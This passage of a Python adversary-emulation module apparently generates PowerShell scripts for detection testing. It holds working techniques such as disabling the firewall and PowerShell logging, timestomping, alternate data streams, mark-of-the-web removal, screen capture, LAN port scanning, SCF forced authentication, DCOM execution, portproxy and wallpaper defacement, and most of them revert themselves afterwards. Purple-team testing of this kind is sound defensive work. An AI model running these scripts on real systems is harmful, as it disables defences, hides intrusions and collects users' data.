        "    $r.result = 'firewall disabled; restore pending in cleanup'\n"
        "  }\n"
        "}\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


def _firewall_disable_cleanup(params):
    tag = params["tag"]
    state = _p(tag, "firewall.state.json")
    return (
        _h() +
        _FIREWALL_HELPERS +
        "$state = " + _q(state) + "\n"
        "$r = [ordered]@{ technique = 'firewall_disable_cleanup'; state_file = $state; "
        "removed = $true; restored = $false }\n"
        "if (-not (Test-Path $state)) {\n"
        "  $r.already_clean = $true\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "try {\n"
        "  $obj = Get-Content -Path $state -Raw -ErrorAction Stop | ConvertFrom-Json -ErrorAction Stop\n"
        "  $orig = [ordered]@{}\n"
        "  foreach ($p in $obj.original.PSObject.Properties) { $orig[[string]$p.Name] = [bool]$p.Value }\n"
        "  if ($orig.Count -eq 0) { throw 'state has no original profile map' }\n"
        "  $ok = Set-LogSimFwState $orig\n"
        "  $verified = Test-LogSimFwState $orig\n"
        "  $r.restored = [bool]($ok -and $verified)\n"
        "  if ($r.restored) {\n"
        "    Remove-Item -Force $state -ErrorAction SilentlyContinue\n"
        "    $r.removed = -not (Test-Path $state)\n"
        "  } else {\n"
        "    $r.removed = $false\n"
        "    $r.restore_error = 'could not restore original firewall profile state'\n"
        "  }\n"
        "} catch { $r.removed = $false; $r.restore_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


def _event_channel_helpers():
    channel = "Microsoft-Windows-PowerShell/Operational"
    return (
        "function Get-LogSimChanState($chan) {\n"
        "  try { $l = Get-WinEvent -ListLog $chan -ErrorAction Stop; return [bool]$l.IsEnabled } catch {\n"
        "    $txt = (& wevtutil.exe gl $chan 2>&1 | Out-String)\n"
        "    if ($txt -match '(?im)^\\s*enabled:\\s*true\\s*$') { return $true }\n"
        "    if ($txt -match '(?im)^\\s*enabled:\\s*false\\s*$') { return $false }\n"
        "    throw 'could not read channel enabled state'\n"
        "  }\n"
        "}\n"
        "function Set-LogSimChanState($chan, $enable) {\n"
        "  $arg = if ($enable) { '/e:true' } else { '/e:false' }\n"
        "  $out = (& wevtutil.exe sl $chan $arg 2>&1 | Out-String)\n"
        "  return ($LASTEXITCODE -eq 0)\n"
        "}\n"
    ), channel


def _event_channel_disable_execute(params):
    tag = params["tag"]
    state = _p(tag, "event-channel.state.json")
    helpers, channel = _event_channel_helpers()
    sustain = "$true" if _sustain_enabled(params) else "$false"
    return (
        _h() +
        helpers +
        "$chan = " + _q(channel) + "\n"
        "$state = " + _q(state) + "\n"
        "$sustain = " + sustain + "\n"
        "$r = [ordered]@{ technique = 'event_channel_disable'; channel = $chan; state_file = $state }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $state) | Out-Null\n"
        "$captured = $false\n"
        "$was = $false\n"
        "try { $was = Get-LogSimChanState $chan; $captured = $true }\n"
        "catch { $r.exec_error = $_.Exception.Message }\n"
        "$r.original_captured = $captured\n"
        "if (-not $captured) {\n"
        "  $r.was_enabled = $null; $r.disabled = $false; $r.changed = $false\n"
        "  $r.restore_deferred = $false; $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.result = 'could not read channel state; not modified'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "$r.was_enabled = [bool]$was\n"
        "if (-not $was) {\n"
        "  $r.disabled = $true; $r.changed = $false; $r.restore_deferred = $false\n"
        "  $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.result = 'channel already disabled; no change made'\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "$stateSaved = $false\n"
        "try {\n"
        "  $stateObj = [ordered]@{ technique = 'event_channel_disable'; channel = $chan; "
        "was_enabled = [bool]$was; captured_at = (Get-Date).ToString('o') }\n"
        "  $stateObj | ConvertTo-Json -Depth 8 -Compress | "
        "Set-Content -Path $state -Encoding ASCII -ErrorAction Stop\n"
        "  $stateSaved = Test-Path $state\n"
        "} catch { $r.state_error = $_.Exception.Message }\n"
        "$r.apply_rc = -1\n"
        "try { $null = Set-LogSimChanState $chan $false; $r.apply_rc = $LASTEXITCODE } catch { $r.apply_error = $_.Exception.Message }\n"
        "$now = $null\n"
        "try { $now = Get-LogSimChanState $chan } catch { $r.verify_error = $_.Exception.Message }\n"
        "$r.disabled = ($now -eq $false)\n"
        "$r.changed = [bool]($r.disabled -and $was)\n"
        "if (-not $r.changed) {\n"
        "  if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "  $r.restore_deferred = $false; $r.cleanup_needed = $false; $r.reverted = $false\n"
        "  $r.result = 'channel disable blocked or made no change'\n"
        "} elseif ($sustain -and $stateSaved) {\n"
        "  $r.restore_deferred = $true; $r.cleanup_needed = $true; $r.reverted = $false\n"
        "  $r.result = 'channel disabled; original state held until cleanup'\n"
        "} else {\n"
        "  $ok = Set-LogSimChanState $chan ([bool]$was)\n"
        "  $cur = $true\n"
        "  try { $cur = Get-LogSimChanState $chan } catch {}\n"
        "  $r.reverted = [bool]($ok -and ($cur -eq [bool]$was))\n"
        "  if ($r.reverted) {\n"
        "    if (Test-Path $state) { Remove-Item -Force $state -ErrorAction SilentlyContinue }\n"
        "    $r.restore_deferred = $false; $r.cleanup_needed = $false\n"
        "    $r.result = 'channel disabled then restored to original state'\n"
        "  } else {\n"
        "    $r.restore_deferred = $false; $r.cleanup_needed = $true\n"
        "    $r.restore_error = 'failed to restore channel state; cleanup will retry'\n"
        "    $r.result = 'channel disabled; restore pending in cleanup'\n"
        "  }\n"
        "}\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


def _event_channel_disable_cleanup(params):
    tag = params["tag"]
    state = _p(tag, "event-channel.state.json")
    helpers, _channel = _event_channel_helpers()
    return (
        _h() +
        helpers +
        "$state = " + _q(state) + "\n"
        "$r = [ordered]@{ technique = 'event_channel_disable_cleanup'; state_file = $state; "
        "removed = $true; restored = $false }\n"
        "if (-not (Test-Path $state)) {\n"
        "  $r.already_clean = $true\n"
        "  $r | ConvertTo-Json -Depth 8 -Compress\n"
        "  return\n"
        "}\n"
        "try {\n"
        "  $obj = Get-Content -Path $state -Raw -ErrorAction Stop | ConvertFrom-Json -ErrorAction Stop\n"
        "  $chan = [string]$obj.channel\n"
        "  if (-not $chan) { throw 'state has no channel name' }\n"
        "  $was = [bool]$obj.was_enabled\n"
        "  $ok = Set-LogSimChanState $chan $was\n"
        "  $cur = $null\n"
        "  try { $cur = Get-LogSimChanState $chan } catch {}\n"
        "  $r.restored = [bool]($ok -and ($cur -eq $was))\n"
        "  if ($r.restored) {\n"
        "    Remove-Item -Force $state -ErrorAction SilentlyContinue\n"
        "    $r.removed = -not (Test-Path $state)\n"
        "  } else {\n"
        "    $r.removed = $false\n"
        "    $r.restore_error = 'could not restore original channel state'\n"
        "  }\n"
        "} catch { $r.removed = $false; $r.restore_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Depth 8 -Compress\n"
    )


def _acl_everyone_full_execute(params):
    tag = params["tag"]
    d = _p(tag, "acl")
    return (
        _h() +
        "$dir = " + _q(d) + "\n"
        "$r = [ordered]@{ technique = 'acl_everyone_full'; dir = $dir }\n"
        "New-Item -ItemType Directory -Force -Path $dir | Out-Null\n"
        "Set-Content -Path (Join-Path $dir 'marker.txt') -Value 'logsim acl' -Encoding ASCII\n"
        "try {\n"
        "  & icacls.exe $dir '/grant' '*S-1-1-0:(OI)(CI)F' 2>&1 | Out-Null\n"
        "  $r.granted = ($LASTEXITCODE -eq 0)\n"
        "  $acl = (& icacls.exe $dir 2>&1 | Out-String)\n"
        "  $r.everyone_present = ($acl -match 'Everyone' -or $acl -match 'S-1-1-0')\n"
        "} catch { $r.granted = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "try { & icacls.exe $dir '/remove:g' '*S-1-1-0' 2>&1 | Out-Null; $r.reverted = ($LASTEXITCODE -eq 0) } catch {}\n"
        "if ($r.granted) { $r.result = 'Everyone:F granted then removed' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _timestomp_execute(params):
    tag = params["tag"]
    f = _p(tag, "timestomp.txt")
    return (
        _h() +
        "$f = " + _q(f) + "\n"
        "$r = [ordered]@{ technique = 'timestomp'; file = $f }\n"
        "try {\n"
        "  Set-Content -Path $f -Value ('timestomp-' + " + _q(tag) + ") -Encoding ASCII\n"
        "  $fake = [datetime]'2019-03-04 05:06:07'\n"
        "  $i = Get-Item $f\n"
        "  $r.before = $i.LastWriteTime.ToString('o')\n"
        "  $i.CreationTime = $fake; $i.LastWriteTime = $fake; $i.LastAccessTime = $fake\n"
        "  $j = Get-Item $f\n"
        "  $r.after = $j.LastWriteTime.ToString('o')\n"
        "  $r.stomped = ($j.LastWriteTime.Year -eq 2019)\n"
        "} catch { $r.stomped = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.stomped) { $r.result = 'timestamps backdated to 2019-03-04' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _ads_hidden_execute(params):
    tag = params["tag"]
    f = _p(tag, "ads-carrier.txt")
    return (
        _h() +
        "$f = " + _q(f) + "\n"
        "$r = [ordered]@{ technique = 'ads_hidden'; carrier = $f }\n"
        "try {\n"
        "  Set-Content -Path $f -Value 'carrier' -Encoding ASCII\n"
        "  Set-Content -Path $f -Stream logsim -Value ('hidden-' + " + _q(tag) + ") -Encoding ASCII\n"
        "  $s = Get-Item -Path $f -Stream logsim -ErrorAction Stop\n"
        "  $r.stream = $s.Stream\n"
        "  $r.bytes = $s.Length\n"
        "  $r.created = $true\n"
        "} catch { $r.created = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.created) { $r.result = 'alternate data stream logsim created' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _motw_remove_execute(params):
    tag = params["tag"]
    f = _p(tag, "motw.txt")
    return (
        _h() +
        "$f = " + _q(f) + "\n"
        "$r = [ordered]@{ technique = 'motw_remove'; file = $f }\n"
        "try {\n"
        "  Set-Content -Path $f -Value 'downloaded content' -Encoding ASCII\n"
        "  $z = \"[ZoneTransfer]`r`nZoneId=3`r`nReferrerUrl=http://example.invalid/logsim`r`n\"\n"
        "  Set-Content -Path $f -Stream Zone.Identifier -Value $z -Encoding ASCII\n"
        "  $r.zone_written = [bool](Get-Item -Path $f -Stream Zone.Identifier -ErrorAction SilentlyContinue)\n"
        "  Unblock-File -Path $f -ErrorAction Stop\n"
        "  $r.zone_removed = -not [bool](Get-Item -Path $f -Stream Zone.Identifier -ErrorAction SilentlyContinue)\n"
        "} catch { $r.exec_error = $_.Exception.Message }\n"
        "if ($r.zone_written) { $r.result = 'Zone.Identifier written then removed by Unblock-File' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Collection / discovery / impact
# ══════════════════════════════════════════════════════════════════════════════

def _screen_capture_execute(params):
    tag = params["tag"]
    png = _p(tag, "screen.png")
    return (
        _h() +
        "$png = " + _q(png) + "\n"
        "$r = [ordered]@{ technique = 'screen_capture'; png = $png }\n"
        "try {\n"
        "  Add-Type -AssemblyName System.Windows.Forms -ErrorAction Stop\n"
        "  Add-Type -AssemblyName System.Drawing -ErrorAction Stop\n"
        "  $b = [System.Windows.Forms.SystemInformation]::VirtualScreen\n"
        "  $bmp = New-Object System.Drawing.Bitmap $b.Width, $b.Height\n"
        "  $g = [System.Drawing.Graphics]::FromImage($bmp)\n"
        "  $g.CopyFromScreen($b.Left, $b.Top, 0, 0, $bmp.Size)\n"
        "  $bmp.Save($png, [System.Drawing.Imaging.ImageFormat]::Png)\n"
        "  $g.Dispose(); $bmp.Dispose()\n"
        "  $fi = Get-Item $png\n"
        "  $r.bytes = $fi.Length\n"
        "  $r.captured = ($fi.Length -gt 0)\n"
        "} catch { $r.captured = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.captured) { $r.result = ('screen captured to ' + $r.bytes + ' bytes') }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _port_scan_execute(params):
    return (
        _h() +
        "$r = [ordered]@{ technique = 'port_scan'; ports = @(445,3389,5985) }\n"
        "$open = @()\n"
        "$scanned = 0\n"
        "foreach ($h in 1..24) {\n"
        "  foreach ($p in 445,3389,5985) {\n"
        "    $t = '192.168.0.' + $h\n"
        "    $scanned++\n"
        "    $c = New-Object System.Net.Sockets.TcpClient\n"
        "    try {\n"
        "      $ar = $c.BeginConnect($t, $p, $null, $null)\n"
        "      if ($ar.AsyncWaitHandle.WaitOne(150)) { $c.EndConnect($ar); $open += ($t + ':' + $p) }\n"
        "    } catch {}\n"
        "    $c.Close()\n"
        "  }\n"
        "}\n"
        "$r.scanned = $scanned\n"
        "$r.open = $open\n"
        "$r.result = ('scanned ' + $scanned + ' host/port pairs; ' + $open.Count + ' open')\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _forced_auth_scf_execute(params):
    tag = params["tag"]
    scf = _p(tag, "forced.scf")
    body = (
        "[Shell]\r\nCommand=2\r\n"
        "IconFile=\\\\127.0.0.1\\share\\logsim.ico\r\n"
        "[Taskbar]\r\nCommand=ToggleDesktop\r\n"
    )
    return (
        _h() +
        "$scf = " + _q(scf) + "\n"
        "$r = [ordered]@{ technique = 'forced_auth_scf'; scf = $scf }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $scf) | Out-Null\n"
        "Set-Content -Path $scf -Value " + _q(body) + " -Encoding ASCII\n"
        "try { Add-Type -AssemblyName System.Drawing -ErrorAction Stop; "
        "[System.Drawing.Icon]::ExtractAssociatedIcon($scf) | Out-Null; $r.icon_loaded = $true } "
        "catch { $r.icon_loaded = $false; $r.exec_error = $_.Exception.Message }\n"
        "try { Start-Process -FilePath 'explorer.exe' -ArgumentList ('/select,' + $scf) -PassThru -ErrorAction SilentlyContinue | Out-Null } catch {}\n"
        "Start-Sleep -Seconds 3\n"
        "$r.result = 'SCF with a UNC icon target rendered (SMB auth attempt to 127.0.0.1)'\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _dcom_mmc20_execute(params):
    tag = params["tag"]
    marker = _p(tag, "dcom.marker")
    return (
        _h() +
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'dcom_mmc20' }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  $mmc = [Activator]::CreateInstance([type]::GetTypeFromProgID('MMC20.Application'))\n"
        "  $mmc.Document.ActiveView.ExecuteShellCommand('cmd.exe', $null, ('/c echo dcom-" + tag + ">' + $marker), '7')\n"
        "  $r.instantiated = $true\n"
        "} catch { $r.instantiated = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 4\n"
        "$r.marker_created = Test-Path $marker\n"
        "if ($r.marker_created) { $r.result = 'MMC20.Application executed the shell command' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _portproxy_execute(params):
    return (
        _h() +
        "$r = [ordered]@{ technique = 'portproxy'; listen = '127.0.0.1:47099' }\n"
        "try {\n"
        "  & netsh.exe interface portproxy add v4tov4 listenport=47099 listenaddress=127.0.0.1 connectport=445 connectaddress=127.0.0.1 2>&1 | Out-Null\n"
        "  $r.added = ($LASTEXITCODE -eq 0)\n"
        "  $r.rules = (& netsh.exe interface portproxy show v4tov4 2>&1 | Out-String)\n"
        "} catch { $r.added = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 2\n"
        "try { & netsh.exe interface portproxy delete v4tov4 listenport=47099 listenaddress=127.0.0.1 2>&1 | Out-Null; $r.reverted = ($LASTEXITCODE -eq 0) } catch {}\n"
        "if ($r.added) { $r.result = 'portproxy rule added then removed' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


_WALL_CS = """
using System;
using System.Runtime.InteropServices;
public class LogSimWall {
  [DllImport("user32.dll", CharSet=CharSet.Auto)]
  public static extern int SystemParametersInfo(int uAction, int uParam, string lpvParam, int fuWinIni);
  public static void Set(string p) { SystemParametersInfo(20, 0, p, 3); }
}
"""


def _wallpaper_deface_execute(params):
    tag = params["tag"]
    bmp = _p(tag, "deface.bmp")
    return (
        _h() +
        "$bmp = " + _q(bmp) + "\n"
        "$r = [ordered]@{ technique = 'wallpaper_deface'; bmp = $bmp }\n"
        "try {\n"
        "  Add-Type -AssemblyName System.Drawing -ErrorAction Stop\n"
        "  Add-Type -TypeDefinition " + _q(_WALL_CS) + " -ErrorAction Stop\n"
        "  $img = New-Object System.Drawing.Bitmap 800, 600\n"
        "  $g = [System.Drawing.Graphics]::FromImage($img)\n"
        "  $g.Clear([System.Drawing.Color]::DarkRed)\n"
        "  $font = New-Object System.Drawing.Font 'Arial', 28, ([System.Drawing.FontStyle]::Bold)\n"
        "  $g.DrawString('LOGSIM DEFACEMENT ' + " + _q(tag) + ", $font, [System.Drawing.Brushes]::White, 40, 260)\n"
        "  $g.Dispose()\n"
        "  $img.Save($bmp, [System.Drawing.Imaging.ImageFormat]::Bmp)\n"
        "  $img.Dispose()\n"
        "  $r.previous = (Get-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallPaper -ErrorAction SilentlyContinue).WallPaper\n"
        "  $r.previous_style = (Get-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallpaperStyle -ErrorAction SilentlyContinue).WallpaperStyle\n"
        "  Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallPaper -Value $bmp\n"
        "  Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallpaperStyle -Value '0'\n"
        "  [LogSimWall]::Set($bmp)\n"
        "  $r.changed = $true\n"
        "} catch { $r.changed = $false; $r.exec_error = $_.Exception.Message }\n"
        "Start-Sleep -Seconds 3\n"
        "try {\n"
        "  if ($r.previous) { Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallPaper -Value $r.previous; [LogSimWall]::Set($r.previous) }\n"
        "  else { Remove-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallPaper -ErrorAction SilentlyContinue; [LogSimWall]::Set('') }\n"
        "  if ($null -ne $r.previous_style) { Set-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop' -Name WallpaperStyle -Value $r.previous_style }\n"
        "  $r.reverted = $true\n"
        "} catch { $r.reverted = $false }\n"
        "if ($r.changed) { $r.result = 'wallpaper changed then restored' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


# ══════════════════════════════════════════════════════════════════════════════
# Cleanup
# ══════════════════════════════════════════════════════════════════════════════

def _cmstp_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "cmstp.inf"),
                                  _p(p["tag"], "cmstp.marker")])(params)


def _rundll32_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "rundll32.marker")])(params)


def _wmic_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "wmic.xsl"),
                                  _p(p["tag"], "wmic.marker")])(params)


def _certutil_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "decode.b64"),
                                  _p(p["tag"], "decoded.bat"),
                                  _p(p["tag"], "certutil.marker")])(params)


def _csc_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "compile.cs"),
                                  _p(p["tag"], "compiled.exe"),
                                  _p(p["tag"], "compiled.pdb"),
                                  _p(p["tag"], "csc.marker")])(params)


def _cscript_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "script.vbs"),
                                  _p(p["tag"], "cscript.marker")])(params)


def _inject_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "notepad.pid")])(params)


def _keyboard_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "keyboard.log")])(params)


def _ifeo_remove_cleanup(image: str) -> str:
    """Remove only the Debugger value we set, then the key only if that left it
    empty -- an existing IFEO key for the image belongs to the box, not to us."""
    return (
        "$key = " + _q(_ifeo_key(image)) + "\n"
        "if (Test-Path $key) {\n"
        "  Remove-ItemProperty -Path $key -Name Debugger -ErrorAction SilentlyContinue\n"
        "  $names = @((Get-Item $key).GetValueNames())\n"
        "  $subs = @(Get-ChildItem $key -ErrorAction SilentlyContinue)\n"
        "  if ($names.Count -eq 0 -and $subs.Count -eq 0) { Remove-Item -Path $key -Force -ErrorAction SilentlyContinue }\n"
        "}\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _ifeo_cleanup(params):
    return _ifeo_remove_cleanup("notepad.exe")


def _sethc_cleanup(params):
    return _ifeo_remove_cleanup("sethc.exe")


def _active_setup_cleanup(params):
    return _reg_cleanup(lambda p: [
        "HKLM:\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Active Setup\\"
        f"Installed Components\\{_guid(p['tag'], 'activesetup')}"])(params)


def _com_cleanup(params):
    tag = params["tag"]
    key = "HKCU:\\Software\\Classes\\CLSID\\" + _guid(tag, "com")
    files = ",".join(_q(f) for f in (_p(tag, "hijack.sct"),
                                     _p(tag, "comhijack.marker")))
    return (
        "$key = " + _q(key) + "\n"
        "if (Test-Path $key) { Remove-Item -Path $key -Recurse -Force -ErrorAction SilentlyContinue }\n"
        "foreach ($p in @(" + files + ")) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "@{ removed = $true } | ConvertTo-Json -Compress\n"
    )


def _acl_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "acl")])(params)


def _timestomp_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "timestomp.txt")])(params)


def _ads_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "ads-carrier.txt")])(params)


def _motw_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "motw.txt")])(params)


def _screen_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "screen.png")])(params)


def _scf_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "forced.scf")])(params)


def _dcom_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "dcom.marker")])(params)


def _portproxy_cleanup(params):
    return ("try { & netsh.exe interface portproxy delete v4tov4 listenport=47099 "
            "listenaddress=127.0.0.1 2>&1 | Out-Null } catch {}\n"
            "@{ removed = $true } | ConvertTo-Json -Compress\n")


def _wallpaper_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "deface.bmp")])(params)


def _noop_cleanup(params):
    return "@{ removed = $true } | ConvertTo-Json -Compress\n"


ACTIVITY_PAYLOADS = {
    # Execution / proxy execution
    "cmstp_inf": {
        "description": "cmstp.exe silent INF install whose RunPreSetupCommands spawns a child (T1218.003)",
        "execute": _cmstp_inf_execute, "cleanup": _cmstp_cleanup,
        "judge": _judge("cmstp INF"), "needs": ("tag",)},
    "rundll32_shellexec": {
        "description": "rundll32 shell32.dll,ShellExec_RunDLL proxy-executes a child (T1218.011)",
        "execute": _rundll32_shellexec_execute, "cleanup": _rundll32_cleanup,
        "judge": _judge("rundll32 ShellExec"), "needs": ("tag",)},
    "wmic_xsl": {
        "description": "wmic /format: loads a local XSL whose JScript runs a child (T1220)",
        "execute": _wmic_xsl_execute, "cleanup": _wmic_cleanup,
        "judge": _judge("wmic XSL"), "needs": ("tag",)},
    "certutil_decode": {
        "description": "certutil -decode a base64 script, then run it (T1140)",
        "execute": _certutil_decode_execute, "cleanup": _certutil_cleanup,
        "judge": _judge("certutil decode"), "needs": ("tag",)},
    "csc_compile": {
        "description": "csc.exe compiles a C# marker program at runtime, then runs it (T1027.004)",
        "execute": _csc_compile_execute, "cleanup": _csc_cleanup,
        "judge": _judge("csc compile"), "needs": ("tag",)},
    "cscript_vbs": {
        "description": "cscript //nologo runs a VBScript that spawns a child (T1059.005)",
        "execute": _cscript_vbs_execute, "cleanup": _cscript_cleanup,
        "judge": _judge("cscript VBScript"), "needs": ("tag",)},

    # Credential access
    "remote_thread_inject": {
        "description": "OpenProcess + VirtualAllocEx + WriteProcessMemory + CreateRemoteThread into notepad (T1055)",
        "execute": _remote_thread_inject_execute, "cleanup": _inject_cleanup,
        "judge": _judge("remote-thread injection"), "needs": ("tag",)},
    "cred_store_enum": {
        "description": "cmdkey /list and vaultcmd /listcreds enumeration of Windows Credentials (T1555.004)",
        "execute": _cred_store_enum_execute, "cleanup": _noop_cleanup,
        "judge": _judge("credential-store enumeration"), "needs": ()},
    "keyboard_hook": {
        "description": "SetWindowsHookEx WH_KEYBOARD_LL installed for 15 s, then unhooked (T1056.001)",
        "execute": _keyboard_hook_execute, "cleanup": _keyboard_cleanup,
        "judge": _judge("keyboard hook"), "needs": ("tag",)},

    # Persistence
    "ifeo_debugger": {
        "description": "IFEO Debugger on notepad.exe, then launch notepad; key removed in cleanup (T1546.012)",
        "execute": _ifeo_debugger_execute, "cleanup": _ifeo_cleanup,
        "judge": _judge("IFEO debugger"), "needs": ("tag",)},
    "accessibility_backdoor": {
        "description": "IFEO Debugger on sethc.exe (accessibility backdoor); key removed in cleanup (T1546.008)",
        "execute": _accessibility_backdoor_execute, "cleanup": _sethc_cleanup,
        "judge": _judge("accessibility backdoor"), "needs": ("tag",)},
    "active_setup": {
        "description": "Active Setup StubPath under Installed Components; key removed in cleanup (T1547.014)",
        "execute": _active_setup_execute, "cleanup": _active_setup_cleanup,
        "judge": _judge("Active Setup"), "needs": ("tag",)},
    "com_hijack": {
        "description": "HKCU CLSID InprocServer32 -> scrobj.dll with a scriptlet, then instantiate (T1546.015)",
        "execute": _com_hijack_execute, "cleanup": _com_cleanup,
        "judge": _judge("COM hijack"), "needs": ("tag",)},

    # Defense evasion
    "firewall_disable": {
        "description": "netsh advfirewall all profiles off; reverts to captured original "
                       "state immediately standalone, or holds until cleanup in a "
                       "chain/sustain request (T1562.004)",
        "execute": _firewall_disable_execute, "cleanup": _firewall_disable_cleanup,
        "judge": _judge("firewall disable"), "needs": ("tag",)},
    "event_channel_disable": {
        "description": "wevtutil disables PowerShell/Operational; reverts to captured "
                       "original state immediately standalone, or holds until cleanup "
                       "in a chain/sustain request (T1562.002)",
        "execute": _event_channel_disable_execute,
        "cleanup": _event_channel_disable_cleanup,
        "judge": _judge("event-channel disable"), "needs": ("tag",)},
    "acl_everyone_full": {
        "description": "icacls grants Everyone:(OI)(CI)F on a scratch dir, then removes it (T1222.001)",
        "execute": _acl_everyone_full_execute, "cleanup": _acl_cleanup,
        "judge": _judge("Everyone:F ACL"), "needs": ("tag",)},
    "timestomp": {
        "description": "Backdate a dropped file's creation/write/access times to 2019 (T1070.006)",
        "execute": _timestomp_execute, "cleanup": _timestomp_cleanup,
        "judge": _judge("timestomp"), "needs": ("tag",)},
    "ads_hidden": {
        "description": "Write a hidden alternate data stream on a carrier file (T1564.004)",
        "execute": _ads_hidden_execute, "cleanup": _ads_cleanup,
        "judge": _judge("alternate data stream"), "needs": ("tag",)},
    "motw_remove": {
        "description": "Write a Zone.Identifier mark-of-the-web, then clear it with Unblock-File (T1553.005)",
        "execute": _motw_remove_execute, "cleanup": _motw_cleanup,
        "judge": _judge("mark-of-the-web removal"), "needs": ("tag",)},

    # Collection / discovery / impact
    "screen_capture": {
        "description": "GDI CopyFromScreen to a PNG, deleted in cleanup (T1113)",
        "execute": _screen_capture_execute, "cleanup": _screen_cleanup,
        "judge": _judge("screen capture"), "needs": ("tag",)},
    "port_scan": {
        "description": "TcpClient connect scan of 24 LAN hosts on 445/3389/5985 (T1046)",
        "execute": _port_scan_execute, "cleanup": _noop_cleanup,
        "judge": _judge("port scan"), "needs": ()},
    "forced_auth_scf": {
        "description": "Drop an SCF whose icon points at \\\\127.0.0.1, then render it (T1187)",
        "execute": _forced_auth_scf_execute, "cleanup": _scf_cleanup,
        "judge": _judge("forced authentication (.scf)"), "needs": ("tag",)},
    "dcom_mmc20": {
        "description": "Instantiate MMC20.Application and ExecuteShellCommand a child (T1021.003)",
        "execute": _dcom_mmc20_execute, "cleanup": _dcom_cleanup,
        "judge": _judge("DCOM MMC20.Application"), "needs": ("tag",)},
    "portproxy": {
        "description": "netsh interface portproxy v4tov4 rule added, then deleted (T1090.001)",
        "execute": _portproxy_execute, "cleanup": _portproxy_cleanup,
        "judge": _judge("portproxy"), "needs": ()},
    "wallpaper_deface": {
        "description": "Draw a defacement BMP, set it as wallpaper, then restore (T1491.001)",
        "execute": _wallpaper_deface_execute, "cleanup": _wallpaper_cleanup,
        "judge": _judge("wallpaper defacement"), "needs": ("tag",)},
}


# ══════════════════════════════════════════════════════════════════════════════
# Tranche 2 -- detection-class coverage (no staged tools)
#
# These close the gaps the first live run exposed: the tenant alerts on scheduled
# tasks, privileged-group changes, file reputation, BITS and signed-binary proxy
# execution, and none of the original 25 payloads reached those detectors. Everything
# here uses only Windows binaries; the only staged-tool dependency is tranche 3.
# ══════════════════════════════════════════════════════════════════════════════

def _wmic_process_create_execute(params):
    tag = params["tag"]
    bat, marker = _p(tag, "wmicproc.cmd"), _p(tag, "wmicproc.marker")
    return (
        _h() +
        "$bat = " + _q(bat) + "\n"
        "$marker = " + _q(marker) + "\n"
        "$r = [ordered]@{ technique = 'wmic_process_create'; bat = $bat }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $bat) | Out-Null\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$body = \"@echo off`r`necho wmicproc-" + tag + ">\" + $marker + \"`r`n\"\n"
        "Set-Content -Path $bat -Value $body -Encoding ASCII\n"
        # wmic.exe lives under System32\wbem, not System32 -- a bare Test-Path missed it.
